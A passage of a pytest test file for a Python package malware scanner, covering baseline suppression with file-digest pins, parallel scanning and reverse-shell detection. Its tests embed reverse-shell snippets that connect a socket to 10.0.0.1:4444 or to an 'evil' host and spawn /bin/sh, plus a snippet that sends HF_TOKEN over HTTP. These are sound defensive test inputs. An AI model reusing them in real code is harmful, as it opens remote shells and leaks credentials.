        sp.urllib.request, "urlopen", lambda req, timeout = 0: _FakeResp(b"\x1f\x8bdata")
    )
    errors: list[str] = []
    sp._resolve_per_spec_with_deps(["x==1.0.0"], str(tmp_path), {}, errors)
    assert errors == []
    assert any(p.name.endswith(".tar.gz") for p in tmp_path.iterdir())


def test_find_safe_version_handles_download_tuple(monkeypatch):
    monkeypatch.setattr(sp, "fetch_pypi_versions", lambda name: ["0.9.0", "1.0.0"])
    monkeypatch.setattr(
        sp,
        "download_packages",
        lambda specs, dest, **kw: ([("foo==0.9.0", "/tmp/foo-0.9.0.whl")], []),
    )
    monkeypatch.setattr(sp, "scan_archive", lambda archive_path, name: [])
    monkeypatch.setattr(sp.os, "makedirs", lambda *a, **k: None)
    monkeypatch.setattr(sp.os, "remove", lambda *a, **k: None)
    monkeypatch.setattr(sp.shutil, "rmtree", lambda *a, **k: None)

    result = sp.find_safe_version("foo", "1.0.0", "/tmp/ignored", max_search = 10)
    assert result == "0.9.0"


def test_run_fix_uses_first_archive_path(monkeypatch):
    monkeypatch.setattr(
        sp,
        "download_packages",
        lambda specs, dest, **kw: ([("foo", "/tmp/foo-1.2.3.whl")], []),
    )
    seen = {}

    def fake_get_downloaded_version(path):
        seen["path"] = path
        return "1.2.3"

    monkeypatch.setattr(sp, "get_downloaded_version", fake_get_downloaded_version)
    monkeypatch.setattr(sp, "find_safe_version", lambda *a, **k: None)
    monkeypatch.setattr(sp.os, "makedirs", lambda *a, **k: None)
    monkeypatch.setattr(sp.shutil, "rmtree", lambda *a, **k: None)

    entries = [
        {
            "name": "foo",
            "is_git": False,
            "spec": "foo",
            "source_file": None,
            "raw_line": "foo",
            "line_num": 1,
        }
    ]
    sp._run_fix({"foo"}, entries, max_search = 10)

    assert seen.get("path") == "/tmp/foo-1.2.3.whl"


def test_pinned_baseline_entry_only_covers_the_reviewed_file(tmp_path):
    """Evidence omits the destination URL, so only a file_sha256 pin catches a repointed endpoint."""
    bl = tmp_path / "bl.json"
    check = "Harvests environment variables/secrets AND makes network calls"
    reviewed = _mk(sp.CRITICAL, "unsloth-zoo", "z/health.py", check, "Env: L1: token")
    reviewed.file_sha256 = "a" * 64
    sp._write_baseline(str(bl), [reviewed])

    # _write_baseline only pins what was already pinned, so a fresh entry is unpinned.
    doc = json.loads(bl.read_text(encoding = "utf-8"))
    assert "file_sha256" not in doc["entries"][0]
    doc["entries"][0]["file_sha256"] = "a" * 64
    bl.write_text(json.dumps(doc), encoding = "utf-8")
    baseline = sp._load_baseline(str(bl))

    active, suppressed = sp._partition_baseline([reviewed], baseline)
    assert suppressed == [reviewed] and active == []

    tampered = _mk(sp.CRITICAL, "unsloth-zoo", "z/health.py", check, "Env: L1: token")
    tampered.file_sha256 = "b" * 64
    active2, suppressed2 = sp._partition_baseline([tampered], baseline)
    assert active2 == [tampered] and suppressed2 == []


def test_unpinned_baseline_entry_is_content_agnostic(tmp_path):
    bl = tmp_path / "bl.json"
    f = _mk(sp.CRITICAL, "p", "a.py", "c1", "L1: x")
    f.file_sha256 = "a" * 64
    sp._write_baseline(str(bl), [f])
    baseline = sp._load_baseline(str(bl))
    assert baseline[sp._finding_key(f)] is None

    other = _mk(sp.CRITICAL, "p", "a.py", "c1", "L1: x")
    other.file_sha256 = "b" * 64
    active, suppressed = sp._partition_baseline([other], baseline)
    assert suppressed == [other] and active == []


def test_write_baseline_preserves_an_existing_pin(tmp_path):
    bl = tmp_path / "bl.json"
    f = _mk(sp.CRITICAL, "p", "a.py", "c1", "L1: x")
    f.file_sha256 = "a" * 64
    sp._write_baseline(str(bl), [f])
    doc = json.loads(bl.read_text(encoding = "utf-8"))
    doc["entries"][0]["file_sha256"] = "a" * 64
    bl.write_text(json.dumps(doc), encoding = "utf-8")

    sp._write_baseline(str(bl), [f])
    doc2 = json.loads(bl.read_text(encoding = "utf-8"))
    assert doc2["entries"][0]["file_sha256"] == "a" * 64


def test_write_baseline_keeps_a_pinned_site_pinned_when_its_evidence_changes(tmp_path):
    """An unpinned re-approval would suppress the finding for any file contents (#12884)."""
    bl = tmp_path / "bl.json"
    old = _mk(sp.HIGH, "p", "a.py", "c1", "L1: x")
    old.file_sha256 = "a" * 64
    sp._write_baseline(str(bl), [old])
    doc = json.loads(bl.read_text(encoding = "utf-8"))
    doc["entries"][0]["file_sha256"] = "a" * 64
    bl.write_text(json.dumps(doc), encoding = "utf-8")

    changed = _mk(sp.HIGH, "p", "a.py", "c1", "L1: x | L2: y")
    changed.file_sha256 = "b" * 64
    fresh = _mk(sp.HIGH, "p", "b.py", "c1", "L1: x")
    fresh.file_sha256 = "c" * 64
    out = tmp_path / "out.json"
    sp._write_baseline(str(out), [changed, fresh], source = str(bl))
    by_file = {e["file"]: e for e in json.loads(out.read_text(encoding = "utf-8"))["entries"]}
    assert by_file["a.py"]["file_sha256"] == "b" * 64
    assert "file_sha256" not in by_file["b.py"]


def test_check_py_file_stamps_the_file_digest():
    src = 'import requests\nimport os\nt = os.environ["HF_TOKEN"]\nrequests.get("http://x", headers={"a": t})\n'
    findings = sp.check_py_file(src, "p/a.py", "p")
    assert findings, "expected at least one finding"
    expected = hashlib.sha256(src.encode("utf-8", "replace")).hexdigest()
    assert all(f.file_sha256 == expected for f in findings)


def test_the_shipped_baseline_hashes_match_their_evidence():
    """Suppression keys on evidence_hash, so a stale hash beside edited evidence suppresses nothing."""
    import json
    import pathlib

    path = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
    entries = json.loads(path.read_text(encoding = "utf-8"))["entries"]
    assert entries, "the shipped baseline is empty"
    wrong = [
        (e.get("package"), e.get("file"), e.get("check"))
        for e in entries
        if e.get("evidence_hash") != sp._evidence_hash(e.get("evidence") or "")
    ]
    assert not wrong, f"evidence_hash does not match evidence: {wrong}"


def _baseline_key(entry):
    """Use the scanner's own key: _load_baseline normalizes package names and sdist roots."""
    return (
        sp._norm_pkg(entry.get("package") or ""),
        sp._relpath_in_package(entry.get("file") or ""),
        entry.get("check"),
        entry.get("evidence_hash"),
    )


def _baseline_duplicates(entries):
    """Distinct pins may share a key; repeated pins, or unpinned beside pinned, are errors."""
    groups = {}
    for entry in entries:
        groups.setdefault(_baseline_key(entry), []).append(entry.get("file_sha256") or None)
    dupes = set()
    for key, pins in groups.items():
        if len(pins) != len(set(pins)) or (None in pins and len(pins) > 1):
            dupes.add(key)
    return dupes


def test_the_shipped_baseline_has_no_duplicate_keys():
    import json
    import pathlib

    path = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "scan_packages_baseline.json"
    entries = json.loads(path.read_text(encoding = "utf-8"))["entries"]
    dupes = _baseline_duplicates(entries)
    assert not dupes, f"duplicate baseline keys: {sorted(dupes)}"


def test_two_reviewed_versions_may_share_a_key_with_distinct_pins(tmp_path):
    import json

    same = dict(
        package = "requests",
        file = "requests/api.py",
        check = "C2 polling/beaconing loop detected",
        severity = "CRITICAL",
        evidence = "L1:     while True:",
        evidence_hash = sp._evidence_hash("L1:     while True:"),
    )
    entries = [dict(file_sha256 = "a" * 64, **same), dict(file_sha256 = "b" * 64, **same)]
    assert not _baseline_duplicates(entries)

    path = tmp_path / "baseline.json"
    path.write_text(json.dumps({"version": 1, "entries": entries}))
    loaded = sp._load_baseline(str(path))
    assert list(loaded.values()) == [{"a" * 64, "b" * 64}], "the loader unions the pins"


@pytest.mark.parametrize(
    "pins",
    [
        (None, None),
        ("c" * 64, "c" * 64),
        (None, "c" * 64),  # unpinned wins, so the pinned entry is inert
        ("c" * 64, None),
    ],
)
def test_a_key_that_says_the_same_thing_twice_is_still_a_duplicate(pins):
    same = dict(
        package = "requests",
        file = "requests/api.py",
        check = "C2 polling/beaconing loop detected",
        evidence_hash = sp._evidence_hash("L1:     while True:"),
    )
    entries = [dict(same, **({"file_sha256": p} if p else {})) for p in pins]
    assert _baseline_duplicates(entries) == {_baseline_key(entries[0])}


def test_the_duplicate_check_sees_through_normalization(tmp_path):
    import json

    same = dict(
        check = "C2 polling/beaconing loop detected",
        severity = "CRITICAL",
        evidence = "L1:     while True:",
        evidence_hash = sp._evidence_hash("L1:     while True:"),
    )
    entries = [
        dict(package = "huggingface_hub", file = "foo-1.0/huggingface_hub/a.py", **same),
        dict(package = "huggingface-hub", file = "huggingface_hub/a.py", **same),
    ]
    assert _baseline_duplicates(entries) == {_baseline_key(entries[0])}

    raw = [(e["package"], e["file"], e["check"], e["evidence_hash"]) for e in entries]
    assert raw[0] != raw[1], "a raw comparison would have called these distinct"

    path = tmp_path / "baseline.json"
    path.write_text(json.dumps({"version": 1, "entries": entries}))
    assert len(sp._load_baseline(str(path))) == 1


def test_the_pool_worker_returns_what_the_serial_call_returns():
    for name in ("malicious_wheel.whl", "clean_wheel.whl", "malicious_sdist.tar.gz"):
        archive = str(FIXTURES / name)
        captured, findings = sp._scan_one((archive, "fixture"))
        assert findings == sp.scan_archive(archive, "fixture"), name
        assert isinstance(captured, str), name


def _oversized_member_wheel(path):
    """The 70 MB member of zeros trips the size cap, giving _scan_one a [WARN] to capture."""
    import zipfile

    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("pkg/huge.py", b"\0" * (sp.HARD_MAX_FILE_BYTES + 4096))
        zf.writestr("pkg/__init__.py", "x = 1\n")
    return path


def test_scanning_in_parallel_finds_exactly_what_scanning_in_series_finds(
    tmp_path, monkeypatch, capsys
):
    """24 archives make 4 workers finish out of order; one oversized member gives stderr a [WARN]."""
    import shutil

    def run(jobs):
        # main() deletes each archive once scanned, so each arm gets its own copies.
        stage = tmp_path / f"stage{jobs}"
        stage.mkdir()
        copies = []
        for i in range(24):
            src = ("malicious_wheel.whl", "clean_wheel.whl", "malicious_sdist.tar.gz")[i % 3]
            dest = stage / f"pkg{i:02d}-{src}"
            shutil.copy(FIXTURES / src, dest)
            copies.append((f"pkg{i:02d}", str(dest)))
        copies.append(("oversized", str(_oversized_member_wheel(stage / "oversized.whl"))))

        monkeypatch.setattr(sp, "download_packages", lambda *a, **k: (copies, []))
        monkeypatch.setattr(
            sys,
            "argv",
            ["scan_packages.py", "--no-baseline", "--jobs", str(jobs)]
            + [name for name, _ in copies],
        )
        capsys.readouterr()
        rc = sp.main()
        captured = capsys.readouterr()
        return rc, captured.out, captured.err

    rc_serial, out_serial, err_serial = run(1)
    rc_parallel, out_parallel, err_parallel = run(4)

    banner = re.compile(r"^  Scanning \d+ archive\(s\) across \d+ workers\.\.\.\n", re.M)
    assert banner.search(out_parallel), "the pool branch did not run"
    out_parallel = banner.sub("", out_parallel)

    assert out_serial == out_parallel, "parallel scan reported different findings"
    assert err_serial == err_parallel, "parallel scan reported different warnings"
    assert rc_serial == rc_parallel
    assert "CRITICAL" in out_serial
    assert "[WARN]" in err_serial


def test_a_stalled_pool_exits_2_not_1(tmp_path, monkeypatch, capsys):
    """A dead worker must exit 2 (incomplete); exit 1 means findings, as SystemExit(message) would give."""
    import shutil

    stage = tmp_path / "archives"
    stage.mkdir()
    copies = []
    for i, name in enumerate(("malicious_wheel.whl", "clean_wheel.whl")):
        dest = stage / f"pkg{i}-{name}"
        shutil.copy(FIXTURES / name, dest)
        copies.append((f"pkg{i}", str(dest)))

    monkeypatch.setattr(sp, "download_packages", lambda *a, **k: (copies, []))

    class _StalledResults:
        def next(self, timeout = None):
            raise sp.multiprocessing.TimeoutError()

    class _StalledPool:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def imap(self, *a, **k):
            return _StalledResults()

    monkeypatch.setattr(
        sp.multiprocessing,
        "get_context",
        lambda _method: type("C", (), {"Pool": lambda _s, processes = None: _StalledPool()})(),
    )
    monkeypatch.setattr(
        sys,
        "argv",
        ["scan_packages.py", "--no-baseline", "--jobs", "4", "pkg0", "pkg1"],
    )

    rc = sp.main()
    captured = capsys.readouterr()

    assert rc == 2, f"a stalled scan must exit 2 (incomplete), got {rc}"
    assert "SCAN INCOMPLETE" in captured.err
    assert "scan stalled" in captured.err


def _tomllib():
    """tomllib is 3.11+, but pytest may collect this file on 3.9/3.10, so fall back to tomli."""
    if sys.version_info >= (3, 11):
        import tomllib
        return tomllib
    return pytest.importorskip("tomli")


def _supported_python_versions(root):
    import re

    tomllib = _tomllib()
    with open(root / "pyproject.toml", "rb") as fh:
        spec = tomllib.load(fh)["project"]["requires-python"]
    lo = re.search(r">=\s*3\.(\d+)", spec)
    hi = re.search(r"<\s*3\.(\d+)", spec)
    assert lo, f"cannot read a floor out of requires-python {spec!r}"
    last = int(hi.group(1)) - 1 if hi else int(lo.group(1))
    return [f"3.{minor}" for minor in range(int(lo.group(1)), last + 1)]


def _audited_requirements(root):
    """Covers both halves of security-audit.yml: pyproject dependencies and studio requirement files."""
    tomllib = _tomllib()
    for req in sorted((root / "studio" / "backend" / "requirements").glob("*.txt")):
        for lineno, raw in enumerate(req.read_text(encoding = "utf-8").splitlines(), 1):
            spec = raw.split("#", 1)[0].strip()
            if spec and not spec.startswith("-") and "git+" not in spec:
                yield f"{req.name}:{lineno}", spec
    with open(root / "pyproject.toml", "rb") as fh:
        project = tomllib.load(fh)["project"]
    declared = list(project["dependencies"])
    declared += list(project["optional-dependencies"]["huggingfacenotorch"])
    for spec in declared:
        if "git+" not in spec:
            yield "pyproject.toml", spec


# First-party only: unsloth-zoo ships in lockstep, so digest-pinned but not version-pinned.
FIRST_PARTY_DIGEST_PINNED = {"unsloth-zoo"}

# Torch stays a range for cuXXX-torchYYY extras; digest pins still reopen; pyproject only.
PYPROJECT_BOUNDED_RANGE_ALLOWED = {"torch"}


def test_digest_pinned_packages_are_pinned_on_every_supported_python():
    """Digest pins need `==` pins covering every supported Python, or an upstream release turns CI red."""
    import json
    import pathlib

    from packaging.markers import Marker
    from packaging.requirements import Requirement

    root = pathlib.Path(__file__).resolve().parents[2]
    baseline = json.loads(
        (root / "scripts" / "scan_packages_baseline.json").read_text(encoding = "utf-8")
    )
    pinned_packages = {
        sp._norm_pkg(e["package"]) for e in baseline["entries"] if e.get("file_sha256")
    }
    assert pinned_packages, "no digest-pinned entries; this guard would be vacuous"
    stray = FIRST_PARTY_DIGEST_PINNED - pinned_packages
    assert not stray, f"exemption names a package with no digest-pinned entry: {sorted(stray)}"
    third_party = pinned_packages - FIRST_PARTY_DIGEST_PINNED
    assert third_party, "every digest-pinned package is exempt; this guard would be vacuous"

    pythons = _supported_python_versions(root)
    assert pythons, "no supported python versions parsed out of requires-python"

    floating = []
    covered: dict[str, set[str]] = {}
    present: set[str] = set()
    for source, spec in _audited_requirements(root):
        try:
            requirement = Requirement(spec)
        except Exception:
            continue
        pkg = sp._norm_pkg(requirement.name)
        if pkg not in third_party:
            continue
        present.add(pkg)
        specifiers = list(requirement.specifier)
        if source == "pyproject.toml" and pkg in PYPROJECT_BOUNDED_RANGE_ALLOWED:
            operators = {s.operator for s in specifiers}
            assert operators & {">=", ">"} and operators & {"<=", "<"}, (
                f"{pkg} is allowed a range in pyproject.toml, but only a bounded one: an "
                f"open-ended spec resolves to whatever ships next; got {spec!r}"
            )
            marker = requirement.marker
            for python in pythons:
                if marker is None or marker.evaluate({"python_version": python}):
                    covered.setdefault(pkg, set()).add(python)
            continue
        exact = (
            len(specifiers) == 1
            and specifiers[0].operator == "=="
            # `==3.*` is a prefix match, not a pin, and pip resolves it to the newest 3.x.
            and not specifiers[0].version.endswith(".*")
        )
        if not exact:
            floating.append(f"{source}: {spec}")
            continue
        marker = requirement.marker
        for python in pythons:
            if marker is None or marker.evaluate({"python_version": python}):
                covered.setdefault(pkg, set()).add(python)

    assert not floating, (
        "these packages carry digest-pinned baseline entries but are not pinned to one "
        "version in what the security audit scans, so it goes red whenever upstream "
        "publishes: " + "; ".join(floating)
    )
    gaps = {
        pkg: sorted(set(pythons) - covered.get(pkg, set()), key = lambda v: int(v.split(".")[1]))
        for pkg in sorted(present)
    }
    gaps = {pkg: missing for pkg, missing in gaps.items() if missing}
    assert not gaps, (
        "a digest-pinned package has no exact pin on some supported Python, so "
        "installing there resolves to nothing at all: "
        + "; ".join(f"{pkg} uncovered on {', '.join(missing)}" for pkg, missing in gaps.items())
    )


def test_the_toml_helpers_run_without_stdlib_tomllib(monkeypatch):
    """CI lacks tomli, so the stdlib parser is registered as tomli to exercise the fallback branch."""
    import builtins
    import importlib

    # Read the real version before patching it.
    parser = (
        importlib.import_module("tomllib")
        if sys.version_info >= (3, 11)
        else pytest.importorskip("tomli")
    )
    monkeypatch.setattr(sys, "version_info", (3, 10, 0, "final", 0))
    monkeypatch.setitem(sys.modules, "tomli", parser)
    real_import = builtins.__import__

    def without_tomllib(name, *args, **kwargs):
        if name == "tomllib":
            raise ModuleNotFoundError("No module named 'tomllib'", name = "tomllib")
        return real_import(name, *args, **kwargs)

    monkeypatch.setattr(builtins, "__import__", without_tomllib)

    assert _supported_python_versions(REPO_ROOT)[0] == "3.9"
    assert any(source == "pyproject.toml" for source, _ in _audited_requirements(REPO_ROOT))


# dup2 needs a socket to mean "reverse shell".


def _reverse_shell_findings(source: str):
    return [
        f
        for f in sp.check_py_file(source, "pkg/module.py", "pkg")
        if f.check == "Reverse shell / bind shell pattern"
    ]


@pytest.mark.parametrize(
    "source",
    [
        # triton 3.8.0's _internal_testing.py shape.
        "import os, tempfile\n"
        "def capture():\n"
        "    tmp = tempfile.TemporaryFile()\n"
        "    saved = os.dup(2)\n"
        "    os.dup2(tmp.fileno(), 2)\n"
        "    os.dup2(saved, 2)\n",
        # torch's elastic redirect plumbing.
        "import os\ndef redirect(to_fd, from_fd):\n    os.dup2(to_fd, from_fd)\n",
    ],
)
def test_dup2_without_a_socket_is_not_a_reverse_shell(source):
    assert _reverse_shell_findings(source) == []


def test_dup2_onto_a_socket_is_still_a_reverse_shell():
    source = (
        "import os, socket, subprocess\n"
        "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        's.connect(("10.0.0.1", 4444))\n'
        "os.dup2(s.fileno(), 0)\n"
        "os.dup2(s.fileno(), 1)\n"
        'subprocess.call(["/bin/sh"])\n'
    )
    found = _reverse_shell_findings(source)
    assert len(found) == 1 and found[0].severity == sp.CRITICAL
    assert "dup2" in found[0].evidence and "socket" in found[0].evidence


def test_socketless_payloads_still_fire():
    assert _reverse_shell_findings('import pty\npty.spawn("/bin/bash")\n')
    assert _reverse_shell_findings(
        "import socket, subprocess\n"
        "s = socket.socket()\n"
        's.connect(("evil", 1))\n'
        'subprocess.call("/bin/sh")\n'
    )


def test_committed_baseline_covers_the_zoo_url_guard():
    path = REPO_ROOT / "scripts" / "scan_packages_baseline.json"
    entries = json.loads(path.read_text(encoding = "utf-8"))["entries"]
    checks = {
        e["check"]
        for e in entries
        if e["package"].replace("_", "-") == "unsloth-zoo"
        and e["file"] == "unsloth_zoo/vision_utils.py"
    }
    assert "Harvests environment variables/secrets AND makes network calls" in checks
    assert "Accesses cloud metadata/IMDS AND makes network calls" in checks


def test_a_named_reverse_shell_keeps_its_original_evidence():
    """Growing evidence for named matches changes evidence_hash and reopens reviewed baseline entries."""
    source = (
        "import os, socket, subprocess\n"
        "def helper():\n"
        "    s = socket.socket()\n"
        '    s.connect(("h", 1))\n'
        '    subprocess.call("/bin/sh")\n'
        "def redirect(fd):\n"
        "    os.dup2(fd, 1)\n"
    )
    found = _reverse_shell_findings(source)
    assert len(found) == 1
    code_only = sp._strip_noncode(source)
    assert found[0].evidence == sp._extract_evidence(
        code_only, sp.RE_REVERSE_SHELL
    ), "evidence for a named alternative must be exactly what it always was"
    assert "Dup:" not in found[0].evidence, "the gate must not author its own evidence"


def test_the_evidence_pattern_is_never_narrowed():
    """Dropping any branch moves the DOTALL span digest and reopens reviewed entries; check_py_file gates dup2."""
    assert sp.RE_REVERSE_SHELL.search("os.dup2(fd, 1)"), (
        "the evidence pattern must still match dup2, or every baselined "
        "reverse-shell entry containing one is re-rendered"
    )
    assert not sp.RE_REVERSE_SHELL_WITHOUT_DUP.search("os.dup2(fd, 1)")
    for probe in ('pty.spawn("/bin/sh")', 'webbrowser.open("data:x")'):
        assert bool(sp.RE_REVERSE_SHELL.search(probe)) == bool(
            sp.RE_REVERSE_SHELL_WITHOUT_DUP.search(probe)
        ), probe


def test_a_socketed_file_renders_what_it_always_rendered():
    source = (
        "import os, socket, subprocess\n"
        "def go():\n"
        "    s = socket.socket()\n"
        '    s.connect(("h", 1))\n'
        "    os.dup2(s.fileno(), 0)\n"
        '    subprocess.call("/bin/sh")\n'
    )
    found = _reverse_shell_findings(source)
    assert len(found) == 1
    code_only = sp._strip_noncode(source)
    assert found[0].evidence == sp._extract_evidence(code_only, sp.RE_REVERSE_SHELL)


def test_the_fixtures_are_published_atomically() -> None:
    """Four xdist workers rewrite these fixed paths while others read, so publishing must be atomic."""
    import os as _os
    from pathlib import Path as _Path

    source = (_Path(__file__).resolve().parent / "fixtures" / "_build.py").read_text(
        encoding = "utf-8"
    )
    assert "os.replace" in source, (
        "the fixture builder no longer publishes through os.replace. A truncate-then-write at a "
        "fixed path races the other xdist workers."
    )
    assert (
        "write_bytes(buf" not in source and "write_bytes(gz_buf" not in source
    ), "the builder writes an archive directly to its final path again"
    assert f"{_os.getpid.__name__}()" in source or "getpid" in source, (
        "the temp name is no longer pid-unique, so the workers collide on the temp file instead of "
        "on the final one"
    )

    import hashlib

    for name, digest in (
        ("malicious_wheel.whl", "fe6927b5"),
        ("clean_wheel.whl", "0c327818"),
        ("malicious_sdist.tar.gz", "7516530a"),
    ):
        got = hashlib.sha256((FIXTURES / name).read_bytes()).hexdigest()
        assert got.startswith(digest), (
            f"{name} now hashes {got[:8]}, not {digest}. These bytes are the same ones that were "
            f"committed before they were generated; a change here means the archives are no longer "
            f"deterministic and the atomic publish above no longer guarantees equivalence."
        )


def test_building_the_fixtures_leaves_the_callers_environment_alone() -> None:
    """build_all() runs in a session fixture, so leaked env vars would outlive it."""
    import os
    import sys

    sys.path.insert(0, str(Path(__file__).resolve().parent / "fixtures"))
    import _build  # noqa: PLC0415

    sentinel = "1234567890"
    previous = os.environ.get("SOURCE_DATE_EPOCH")
    os.environ["SOURCE_DATE_EPOCH"] = sentinel
    try:
        _build.build_all()
        assert os.environ["SOURCE_DATE_EPOCH"] == sentinel, (
            "build_all() overwrote the caller's SOURCE_DATE_EPOCH, which now leaks into every later "
            "test in this worker"
        )
    finally:
        if previous is None:
            os.environ.pop("SOURCE_DATE_EPOCH", None)
        else:
            os.environ["SOURCE_DATE_EPOCH"] = previous


def _reviewed_site_report(tmp_path, entries, findings):
    path = tmp_path / "baseline.json"
    path.write_text(json.dumps({"entries": entries}), encoding = "utf-8")
    loaded = sp._load_baseline(str(path))
    buffer = io.StringIO()
    with contextlib.redirect_stdout(buffer):
        sp._report_reviewed_sites(findings, loaded, str(path))
    return buffer.getvalue()


_EXEC_CHECK = "Advanced obfuscation (marshal/compile/zlib) + exec/eval"


def _exec_entry(evidence, digest = None):
    entry = {
        "package": "unsloth-zoo",
        "file": "unsloth_zoo/compiler.py",
        "check": _EXEC_CHECK,
        "severity": sp.HIGH,
        "evidence": evidence,
        "evidence_hash": sp._evidence_hash(evidence),
    }
    if digest is not None:
        entry["file_sha256"] = digest
    return entry


def _exec_finding(evidence, digest = ""):
    return sp.Finding(
        sp.HIGH, "unsloth-zoo", "unsloth_zoo/compiler.py", _EXEC_CHECK, evidence, digest
    )


def test_an_occurrence_added_to_a_reviewed_file_is_not_called_a_mere_change(tmp_path):
    """Matches aggregate per file, so an appended exec reopens the same key as an edited one."""
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry("L10: exec(compile(src, path, 'exec'))")],
        [_exec_finding("L10: exec(compile(src, path, 'exec'))\nL88: eval(user_supplied)")],
    )
    assert "1 matched line(s) appended to a reviewed file, none gone" in report, report
    assert "read it as you would a new site" in report, report


def test_a_pin_miss_says_the_matched_code_is_unchanged(tmp_path):
    evidence = "L10: exec(compile(src, path, 'exec'))"
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry(evidence, digest = "a" * 64)],
        [_exec_finding(evidence, digest = "b" * 64)],
    )
    assert "same matched code, file digest outside the pin" in report, report
    assert "new matched line(s)" not in report, report


def test_a_rewritten_match_is_called_a_rewrite_and_not_a_new_occurrence(tmp_path):
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry("L10: exec(compile(src, path, 'exec'))")],
        [_exec_finding("L10: exec(compile(src, path, 'exec'), module.__dict__)")],
    )
    assert "1 matched line(s) added and 1 gone: the flagged code was rewritten" in report, report
    assert "appended" not in report, report


def test_a_rewritten_match_still_asks_for_the_full_read(tmp_path):
    """A diff cannot tell a rewrite from a swap, so rewritten matches need the full read."""
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry("L10: exec(compile(src, path, 'exec'))")],
        [_exec_finding("L10: exec(payload)")],
    )
    assert "read it as you would a new site" in report, report


def test_a_match_that_only_disappeared_does_not_ask_for_the_full_read(tmp_path):
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry("L10: exec(one)\nL20: exec(two)")],
        [_exec_finding("L10: exec(one)")],
    )
    assert "1 matched line(s) gone, none added" in report, report
    assert "read it as you would a new site" not in report, report


def test_a_site_that_was_never_reviewed_gets_no_line(tmp_path):
    report = _reviewed_site_report(
        tmp_path,
        [_exec_entry("L10: exec(compile(src, path, 'exec'))")],
        [
            sp.Finding(
                sp.HIGH, "unsloth-zoo", "unsloth_zoo/vllm_utils.py", _EXEC_CHECK, "L4: exec(new)"
            )
        ],
    )
    assert report.strip() == "", report
